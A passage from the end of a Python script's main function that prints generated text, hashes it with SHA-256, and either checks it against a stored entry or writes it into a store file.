    if args.print or not (args.write or args.check):
        sys.stdout.write(text)
    digest = hashlib.sha256(text.encode()).hexdigest()
    if args.check:
        with open(STORE) as handle:
            current = handle.read()
        start = current.find(block_marker())
        stored = current[start:].rstrip() + "\n" if start != -1 else ""
        ok = bool(stored) and digest == hashlib.sha256(stored.encode()).hexdigest()
        print("store entry matches generator: %s (generator sha256 %s)" % (ok, digest[:16]))
        return 0 if ok else 1
    if args.write:
        replace_in_store(text)
        print("wrote entry (sha256 %s) to %s" % (digest[:16], STORE))
    return 0


if __name__ == "__main__":
    sys.exit(main())
